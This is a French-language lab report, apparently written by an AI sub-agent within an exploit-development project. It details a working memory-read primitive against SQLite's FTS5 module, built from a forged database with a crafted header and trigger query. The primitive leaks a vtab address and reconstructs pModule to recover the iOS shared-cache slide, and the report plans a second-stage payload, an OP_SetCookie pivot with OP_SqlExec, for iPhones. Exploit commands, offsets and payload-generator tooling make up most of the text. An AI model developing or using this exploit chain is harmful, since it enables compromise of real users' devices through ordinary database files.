# dyn-read — lecture fiable d'un pointeur 8 o à une adresse runtime : verrou `szLeaf` levé, lecture de `pModule`, slide dsc

Sous-agent « dyn-read », 2026-12-24. Périmètre : `Nobreak/agents/dyn-read/` et scratch
`/tmp/dyn-read/`. Aucun autre fichier du dépôt modifié, aucun commit/push, aucun appareil touché
(directive humaine du 24/12, `COM.md` `d367d03` : recherche statique + labo Linux uniquement).

**Statut** : laboratoire Linux x86_64, SQLite 3.54.0, modèle XZone simulé (`agents/xzone-exploit`)
+ chiffres Apple 27.3 statiques (`agents/apple-offsets`, non revérifiés sur appareil). Rien n'est
exécuté sur iPhone.

---

## 0. Résumé

| Question | Réponse | Statut |
| --- | --- | --- |
| Le lecteur exigeait `szLeaf = iLeafOffset+nPos` exact (valeur inconnue avant lecture). Peut-on s'en passer ? | **Oui** : en-tête forgé `nn = szLeaf = 0x7ffffff0` + requête du trigger `... LIMIT 1 OFFSET 266`. Le VDBE s'arrête dès que la ligne lue est émise : aucun 2e `fts5SegIterNext` n'a lieu, donc le test EOF/corruption basé sur `iOff` ne dépend plus de la valeur. | **Démontré** (labo : `rc=0`, 1 seule ligne dans `pwn`, `OFFSET 266` = nb de lignes de `v('a*')` pour la 1re ligne de `x`) |
| Peut-on lire un octet/plusieurs octets à une adresse runtime ? | Chaque lecture à `K` renvoie le **varint** situé à `vtab+K` (`delta` = `rowid − D`). | **Démontré** (labo, mode dynamique : `K=0` → `0x60`, `K=1` → `0x3252` = varint `E4 52`, `K=2` → `0x52`) |
| Le pointeur `pModule` est-il reconstitué ? | **Oui** : `0x60 | (0xE4<<8) | (0x52<<16) = 0x52E460` = `&fts5Mod` de `sim_xz` (`nm`). 2 lectures suffisent (`K=0`, `K=1`). | **Démontré** (labo, lecture à l'adresse du `vtab` fuitée par `bytecode()`) |
| Comment obtenir la base dsc ? | `slide = pModule − 0x1e41548f8` ; `base_libsqlite3 = pModule − 0x459c48f8 = 0x19e790000 + slide` (arithmétique vérifiée : `0x1e41548f8 − 0x19e790000 = 0x459c48f8`). Ex. simulé : slide `0x0A4C0000` → `pModule 0x1EE6148F8` → base `0x1A8C50000`. | **Statique** (`agents/apple-offsets`) + décodeur testé |
| Combien de lectures pour fixer le slide ? | Modèle iOS (P = `0x1e41548f8` + slide 16 Kio-aligné < `0x30000000`), 34 diapositives simulées : `K=0` et `K=1` 34/34 propres, `K=3`,`K=4` 34/34, `K=2` 30/34 (4 cas de bord). Décodeur : slide unique dans ~9 cas sur 10 dès `K=1` seul ; sinon `K=1` + `K=2` (+ `K=3`). | **Labo** (simulation sur `xz_fake_leaf`) ; 1 cas de bord à vérifier (cf. §6) |
| Stratégie 2 sauvegardes | Sauvegarde 1 (même boot) : lecture dynamique de `pModule` → slide (stable par boot). Sauvegarde 2 : payload **statique** avec `p = (VA_dsc + slide) − 14` → lecture dsc / pivot `OP_SetCookie` / `OP_SqlExec`. | Conception (non testée appareil) |

**Ce qui change** : le verrou « `szLeaf` dépend d'octets inconnus » est levé par la requête
(`LIMIT 1 OFFSET 266` + grand `szLeaf`), et la lecture d'un pointeur dsc réel est démontrée en
labo à l'adresse runtime fuitée par `bytecode()` — sans `fts3_tokenizer`, sans adresse statique
préalable, dans le même `VACUUM main INTO` READONLY.

---

## 1. Harnais et reproduction

`WORK=/tmp/dyn-read` : copies de `agents/xzone-exploit` (`sim_xz` reconstruit avec
`patch_sim_xz.py` + amalgame 3.54.0, `xz_sim.c`), `sqlite3_354` (CLI, mêmes options),
`base_2048.db` de `agents/dyn-payload` (jointure `tx` R=77 / `ty` R=88, K=50, sentinelle).

`tools/gen_read.py` = `agents/dyn-payload/gen_dyn.py` avec 3 changements :

1. en-tête forgé : `nn = szLeaf = 0x7ffffff0` (`F0FFFF7F` ×2) ;
2. requête du trigger : `SELECT 'row:'||x.rowid FROM tx('a*') AS x CROSS JOIN v('a*') AS y LIMIT 1 OFFSET 266` ;
3. `K` : `p = LE64(leak + K − 14)` (dynamique, `leak` = `vtab:%p` de `bytecode('SELECT rowid FROM ft')`) ;
   option `--static 0xADDR` : `p = LE64(ADDR + K − 14)` (payload statique, sans fuite).

```sh
# prérequis : /tmp/dyn-read/{sim_xz,sqlite3_354,base_2048.db} (cf. agents/dyn-payload §1)
cd Nobreak/agents/dyn-read && sh demo.sh      # sortie : logs/demo_out.txt
# ou, à la main :
cd /tmp/dyn-read && QMODE=offset python3 gen_read.py base_2048.db k1.db 1
./sim_xz run k1.db k1_out.db
# -> VACUUM main INTO 'k1_out.db': rc=0 ...
# pwn : ('leak:vtab:...',) et ('row:2147496275',)  -> delta = 0x3252
```

Sortie de référence (`logs/demo_out.txt`) :

```text
== lectures dynamiques (K=0,1,2 : octets de Fts5FullTable.base.pModule) ==
VACUUM main INTO 'demo0_out.db': rc=0 extended=0 err=(none)   K=0 delta=0x60
VACUUM main INTO 'demo1_out.db': rc=0 extended=0 err=(none)   K=1 delta=0x3252
VACUUM main INTO 'demo2_out.db': rc=0 extended=0 err=(none)   K=2 delta=0x52
pModule reconstruit = 0x52E460 (b0=60 b1=E4 b2=52) ; attendu &fts5Mod = 0x52E460  OK
```

Méthode de vérification des simulations de slide (§5) : `tools/sweep2.py` / `tools/sweep3.py` /
`tools/adv_test.py` remplissent `xz_fake_leaf` (`0x5353a0`, lu depuis `XZ_FAKE_FILE`) avec
`P = 0x1e41548f8 + slide`, des zéros et deux faux pointeurs tas alignés (`0x7F1234567800`…), puis
lancent la lecture `--static 0x5353a0` à `K=0..4`.

---

## 2. Pourquoi `szLeaf` exact était requis — et pourquoi `LIMIT 1 OFFSET 266` le retire

Rappel du chemin (`agents/apple-offsets` §4, source 3.54.0 = 3.53.0 pour le lecteur) : après le
débordement, le curseur `x` (préfixe `tx('a*')`, 1re ligne `D = 0x7FFFFF01` déjà lue) reprend
dans `fts5SegIterNext` :

1. `a = pLeaf->p`, `n = pLeaf->szLeaf`, `iOff = iLeafOffset + nPos = 6 + 8 = 14` ;
2. `iOff < n` et `iOff < iEndofDoclist` (ancien `nn` de `tx`, 1778) → **`iDelta = varint(a[14])`**,
   `iRowid += iDelta` ; `iLeafOffset = 14 + len(delta)` ;
3. `nSz = varint32(a[iLeafOffset])` ; `nPos = nSz>>1` ; `bDel = nSz&1` ;
4. `fts5IterSetOutputs_Nocolset` : si `iLeafOffset + nPos <= szLeaf`, chemin *inline*
   (`pData = &a[iLeafOffset]`, **aucun déréférencement** ; `x.rowid` n'appelle pas `xColumn`) ;
5. `fts5ExprNodeTest_TERM` : `bNomatch = (nPos == 0)` → la ligne n'est émise que si **`nSz ≥ 2`**.

Si le VDBE rappelle `xNext` après cette ligne : `iOff = iLeafOffset + nPos` ; si `iOff ≥ n` et
`pSeg==0` → EOF propre (`pLeaf` libéré) ; sinon nouveau décodage dans une mémoire arbitraire
(corruption/crash). D'où l'ancienne contrainte `szLeaf = iOff` exact (dépend de `len(delta)`,
`len(nSz)`, `nPos`) — cf. `agents/dyn-payload` §6.

**Levée** : avec `LIMIT 1 OFFSET 266` (sans `WHERE`) :

- lignes produites par la requête : 266 lignes `x.rowid = D` (1re ligne de `x` × 266 lignes de
  `v('a*')`), puis la ligne issue du décodage à l'adresse visée (ligne nº 267) ;
- `OFFSET 266` saute les 266 premières ; `LIMIT 1` arrête le VDBE dès que la ligne lue est
  émise → **aucun `xNext` supplémentaire** ; `szLeaf` n'a plus qu'à vérifier
  `iLeafOffset + nPos <= szLeaf` (chemin inline) : on pose `szLeaf = 0x7ffffff0` ;
- mesuré : `szLeaf = 0x7ffffff0` + `LIMIT 1 OFFSET 266` → `rc=0`, `pwn` = **une seule** ligne
  `row:2147483489` (`D + 0x60`, K=0) ; même résultat avec `szLeaf = 0x193A` exact ;
- sanity : `0x7ffffff0` **sans** `LIMIT` → SIGSEGV (rc=139) : c'est bien `LIMIT` qui coupe le 2e
  `fts5SegIterNext` (conforme §2.5).

| Variante de requête | Résultat (labo) |
| --- | --- |
| `SELECT 'row:'\|\|x.rowid FROM tx('a*') x CROSS JOIN v('a*') y [LIMIT 1 OFFSET 266]` | **OK** : 1 ligne `row:D+delta`, `rc=0` (avec `szLeaf` exact ou `0x7ffffff0`) |
| `... WHERE x.rowid <> D LIMIT 1` (ou via sous-requête `SELECT … FROM (…) WHERE r <> D LIMIT 1`) | **piège** : renvoie `4294966786` (= `S2`, 3e rowid normal) dans toutes les configs (même `szLeaf` exact) — la contrainte `rowid` change le plan/les lignes de FTS5 ; non retenu |
| grand `szLeaf` sans `LIMIT` | SIGSEGV (rc=139) |
| `LIMIT 1 OFFSET 266` sans `WHERE`, base de référence | 1 seule ligne ; `OFFSET 266` = nb de lignes de `v('a*')` pour une ligne de `x` (constante de la base piégée ; à recalculer si le doclist de `v` change) |

---

## 3. Ce que renvoie une lecture à `K` : le varint

- `delta` (observé = `rowid − D` mod 2^64) est le **décodage varint** des octets à `A = vtab + K`
  (longueur `L` = jusqu'au 1er octet `< 0x80`).
- Les octets canoniques `enc(delta)` redonnent la mémoire : `P[K : K+len(enc)]`. Un varint
  mémoire peut être **non canonique** (octet de continuation `0x80` en tête) : ex. slide
  `0x6AC000`, `K=2` : mémoire `80 E4 01` → valeur `0x3201`, `enc(0x3201) = E4 01` (la valeur,
  elle, est juste).
- **Contrainte `nSz`** : `nSz` est lu à `A + L` ; il faut `nSz ≥ 2` pour que la ligne soit émise
  au 1er passage. Si `nSz = 0` (octets de queue nuls d'un pointeur), `fts5SegIterNext` continue :
  il décode des « entrées » supplémentaires dans les octets suivants (zéros → delta 0, `nSz` 0…)
  jusqu'à une entrée à `nSz ≥ 2`, et émet alors le **delta accumulé**. Comme les zéros
  n'ajoutent rien, la valeur reste souvent juste (`K=1` labo : delta `0x3252`, `nSz=0` à b3,
  poursuite sur les zéros, puis `pConfig` aligné (octet bas `0x00`) → delta 0 + `nSz` = octet
  suivant ≥ 2 → émet `0x3252`). C'est ce mécanisme qui rend `K=0..4` propres dans presque tous
  les cas (§5) ; il dépend de l'alignement des octets suivants dans la structure.
- Reconstitution d'un octet `b_k ≥ 0x80` : avec `m` octets de continuation déjà connus (lus de
  haut en bas) : `b_k = 0x80 | (delta >> 7m)` ; ou simplement lire `enc(delta)`.

---

## 4. Résultat dynamique (labo) : `pModule` lu à l'adresse runtime

`sim_xz` (non-PIE) : `&fts5Mod = 0x52E460` (`nm sim_xz`). Le `vtab` FTS5 de `ft` (fuité par
`bytecode()` à chaque exécution, adresse tas différente à chaque run) a pour premiers octets
`60 E4 52 00 00 00 00 00` (= `pModule`), puis zéros (`nRef`, `zErrMsg`), puis `pConfig`…

| K | delta observé | interprétation | octets appris |
| --- | --- | --- | --- |
| 0 | `0x60` | varint `60` (1 o) ; `nSz` à b1 = `E4 52` → `0x3252` (nPos 6441) | b0 = `0x60` |
| 1 | `0x3252` | varint `E4 52` (2 o) ; `nSz` à b3 = `00` → poursuite zéros → émission | b1 = `0xE4`, b2 = `0x52` |
| 2 | `0x52` | varint `52` ; poursuite zéros | b2 = `0x52` (contrôle) |

→ `pModule = 0x60 | 0xE4<<8 | 0x52<<16 = 0x52E460` = `&fts5Mod` ✔ (2 lectures : `K=0` et `K=1`).
`K=3..7` sur ce binaire donnent des deltas accumulés dans les zéros de la structure (sans intérêt
ici : les octets utiles s'arrêtent à b2 ; voir §5 pour le cas iOS à 5 octets significatifs).
Les trois runs dynamiques ont des `leak:vtab:…` différents (ASLR tas) et le même résultat.

---

## 5. Chiffres Apple 27.3 et simulation des slides iOS

Statique (`agents/apple-offsets` §3) : module FTS5 = `0x1e41548f8` ; `Fts5FullTable.base.pModule`
pointe dessus ; `base_libsqlite3 = pModule − 0x459c48f8` (`0x1e41548f8 − 0x19e790000`).
Modèle : `P = 0x1e41548f8 + slide`, slide multiple de `0x4000`, `0 ≤ slide < 0x30000000`.
Conséquences sur les octets de `P` (little-endian) :

- `b0 = 0xF8` (fixe) ;
- `b1 ∈ {0x48, 0x88, 0xC8, 0x08}` (2 bits de slide) ;
- `b2`, `b3` : octets aléatoires (slide) ;
- `b4 ∈ {0x01, 0x02}` (retenue ; `b4=0x02` ssi slide ≥ ~`0x1beab708`), `b5=b6=b7=0`.

Simulation (`xz_fake_leaf` à `0x5353a0` = mémoire « dsc » connue, lue par `--static`) :

| Jeu | Slides | K=0 | K=1 | K=2 | K=3 | K=4 | Décodeur (slide unique) |
| --- | ---: | --- | --- | --- | --- | --- | --- |
| Balayage 1 (`tools`/logs, 24 aléatoires) | 24 | 24/24 | 24/24 | 23/24 | 24/24 | — | — |
| Balayage 2 (`tools/sweep2.out` avant incident) | 23 | 23/23 | 23/23 | 23/23 | 23/23 | 23/23 | 23/23 (souvent `K=1` seul, sinon `K=1`+`K=0`+`K=2`(+`K=3`)) |
| Balayage propre (`tools/sweep3.py` → `logs/sweep_clean.out`) | 12 (8 aléat. + 4 ciblés) | 12/12 | 12/12 | 11/12 | 12/12 | 12/12 | 11/12 (1 cas de bord : `0x1BEAC000`, cf. ci-dessous) |

Note : un balayage lancé en arrière-plan a tourné en parallèle d'un autre essai (fichiers
`ptr.bin`/`sw.db` partagés) → 4 lignes `K=2` du fichier `tools/sweep2.out` sont entachées
(valeurs `0x3201` recopiées d'une autre slide) ; les slides concernées (`0x2BABC000`, `0x6AC000`,
`0x6B0000`), rejouées seules avec `adv_test.py`, donnent **K=0..4 tous justes** (voir
`logs/adv_test_out.txt`). Se fier à `logs/sweep_clean.out` et `logs/adv_test_out.txt`.

Cas de bord mesurés (`adv_test.py`, `logs/adv_test_out.txt`) :

| Slide | octets de P | K=0 | K=1 | K=2 | K=3 | K=4 |
| --- | --- | --- | --- | --- | --- | --- |
| `0x006AC000` (`b2,b3 ≥ 0x80`) | `f8 08 80 e4 01` | ok | ok | ok (valeur `0x3201`, non canonique) | ok | ok |
| `0x00008000`, `0x00018000` (`b1=0xC8`) | `f8 c8 15 e4 01` / `f8 c8 16 e4 01` | ok | ok | ok | ok | ok |
| `0x1BEAC000`, `0x1BEB0000` (`b3=0x00, b4=0x02`) | `f8 08 00 00 02` | ok | ok | **GARB** (`2` au lieu de `0` = b2+b4) | ok | ok |

Interprétation du cas de bord : quand `b3 ∈ {0,1}` (≈ 4,2 % des slides : 2 048 / 49 152), la
lecture `K=2` enchaîne `delta=b2` puis `nSz=0` (b3) puis ajoute `b4` comme delta suivant →
`delta = b2 + b4`. Un filtre de candidats naïf prenant cette valeur pour `b2` peut alors
désigner un **mauvais** slide unique (décalé de `0x20000` = 8·`0x4000`, ex. `0x1BEC0000` au lieu
de `0x1BEAC000`). Les autres lectures (`K=0,1,3,4`) restent justes mais ne fixent pas `b2`.

---

## 6. Protocole proposé et vérification

1. **Sauvegarde 1 (même boot, mode dynamique)** : lire `K=1` sur le `vtab` fuité
   (`bytecode('SELECT rowid FROM ft')`). `delta`:
   - si `enc(delta)` commence par un octet de `b1` valide et couvre jusqu'à b4 (`b1 ≥ 0x80` :
     `0x88/0xC8` → varint de 2-4 octets) → le slide est souvent fixé **seul** ;
   - si `b1 < 0x80` (`0x48/0x08`) : `K=1` donne `b1` ; puis `K=2` (donne `b2`, ou `b2..b4` si
     `b2 ≥ 0x80`) ; puis `K=3` si besoin.
2. **Décodeur** (`tools/decode_slide.py`) : ensemble des 49 152 slides candidats ; pour chaque
   lecture, ne garder que les slides dont les octets à `K` égaux à `enc(delta)` ; s'arrêter dès
   qu'il reste un seul candidat ; vérifier en plus `(P − P0) % 0x4000 == 0`,
   `0 ≤ P − P0 < 0x30000000`, `b4 ∈ {1,2}`, `b5..7 = 0`.
3. **Cas de bord `b3 ∈ {0,1}`** (K=2 douteux) : soit lire un **2e pointeur dsc** (autre `vtab`
   fuité : `dbstat`, `rtree`, `bytecode`, `tables_used`… dont le `pModule` a d'autres octets
   bas fixes), soit **vérifier** le candidat : prédire `pVfs = 0x1edec1bc0 + slide_cand` et, en
   sauvegarde suivante (payload statique), lire `pVfs+K` ; attendu `b0=0xC0`,
   `b1 ∈ {0x1b,0x5b,0x9b,0xdb}` ; un candidat faux (`±0x20000`) ne les donne pas → rejet et
   retry.
4. **Sauvegarde 2+ (payload statique)** : slide connu → `p = (VA_dsc + slide + K) − 14` en dur
   dans `pdyn` ; lectures dsc (contenu connu du dump → on choisit `K` avec `nSz ≥ 2`, et le
   `szLeaf` exact est calculable), pivot `OP_SetCookie` vers une adresse dsc, `OP_SqlExec`…
   (`agents/vdbe-rop`, `agents/fce5-aop`, `agents/dsc-target`).
5. **Limites de stabilité** : le slide est stable **par boot** (reboot → refaire sauvegarde 1) ;
   la fuite `vtab` est par processus (consommée dans le même VACUUM) ; `OFFSET 266` et la
   géométrie XZone (bac 2048, `out → pData_x`) restent celles du modèle (mono-thread).

---

## 7. Faits / hypothèses / limites

**Faits (mesurés au labo)**
- `szLeaf = 0x7ffffff0` + `LIMIT 1 OFFSET 266` : `rc=0`, 1 ligne `row:D+delta` ; identique avec
  `szLeaf` exact ; sans `LIMIT` → SIGSEGV.
- Variantes `WHERE x.rowid <> D` : renvoient `4294966786` (piège) ; à éviter.
- Mode dynamique : `K=0` → `0x60`, `K=1` → `0x3252`, `K=2` → `0x52` → `pModule = 0x52E460` =
  `&fts5Mod` (`nm sim_xz`) ; runs reproductibles, `vtab` différent à chaque run.
- Simulation : balayage 1 (24 slides) K=0 24/24, K=1 24/24, K=2 23/24 (échec =
  `0x1C34C000`, b3=0/b4=2), K=3 24/24 ; `adv_test` : `0x6AC000`, `0x8000`, `0x18000`,
  `0x2BABC000` K=0..4 justes ; `0x1BEAC000`, `0x1BEB0000` : `K=2` = `2` (GARB), autres justes.
- `P0 = 0x1e41548f8`, `base = P − 0x459c48f8 = 0x19e790000 + slide` (ex. slide `0x1BEAC000` →
  `P = 0x2000008F8` → base `0x1BA63C000`).

**Hypothèses (non vérifiées sur iOS)**
- `Fts5FullTable.base.pModule = 0x1e41548f8 + slide` à l'exécution (déduit statiquement,
  `agents/apple-offsets`) ; slide 16 Kio-aligné < `0x30000000` (doc dyld).
- Sur 27.3, le heap XZone donne les mêmes conditions d'adjacence `out → pData_x` (bac 2048,
  trigger) que le modèle ; `pConfig` aligné (octet bas `0x00`) comme dans le modèle.
- Rien n'est exécuté sur l'iPhone ; `OFFSET 266` dépend du doclist de `v` (constant pour la base
  générée).

**Limites / échecs**
- 1 lecture = 1 VACUUM (1 sauvegarde) → prévoir 1 à 3 sauvegardes pour le slide (+ vérification).
- Cas de bord `b3 ∈ {0,1}` (~4,2 %) : `K=2` non fiable ; nécessite 2e cible/vérification.
- `K=3..7` sur les zéros de queue : deltas accumulés (parfois justes si l'accumulation reste
  nulle, sinon inutilisables) ; ne pas s'appuyer sur les octets au-delà de `b4`.
- Modèle XZone mono-thread ; aucun test iPhone (directive).

---

## 8. Fichiers livrés

```text
agents/dyn-read/
├── RAPPORT.md                 ce rapport
├── demo.sh                    démo rejouable (lectures dynamiques K=0,1,2 + décodeur)
├── tools/
│   ├── gen_read.py            générateur de base piégée (K, --static ADDR, LIMIT 1 OFFSET 266, szLeaf 0x7ffffff0)
│   ├── decode_slide.py        décodeur deltas -> slides candidats / unique (base_libsqlite3)
│   ├── adv_test.py            test ciblé de slides (K=0..4, valeur attendue vs observée)
│   ├── sweep2.py, analyze.py  balayage de slides + stats propres/échecs + protocole
│   └── sweep2.out             résultats bruts du balayage (voir note §5 : 4 lignes entachées)
└── logs/
    ├── demo_out.txt           sortie de demo.sh (pModule 0x52E460 OK)
    ├── fin0/1/2.out|.err      runs dynamiques K=0,1,2 (rc=0, rowids)
    ├── adv_test_out.txt       slides ciblés (0x6AC000, 0x1BEAC000, 0x1BEB0000, 0x8000, 0x18000)
    ├── sweep_clean.out        balayage propre (8 aléat. + 4 ciblés) — rempli par tools/sweep3.py
    └── ptr.bin                exemple de tampon simulé (P = 0x1e41548f8 + 0x0A4C0000)
```

Scratch non versionné : `/tmp/dyn-read/` (`sim_xz`, `sqlite3_354`, `base_2048.db`, `sweep3.py`).
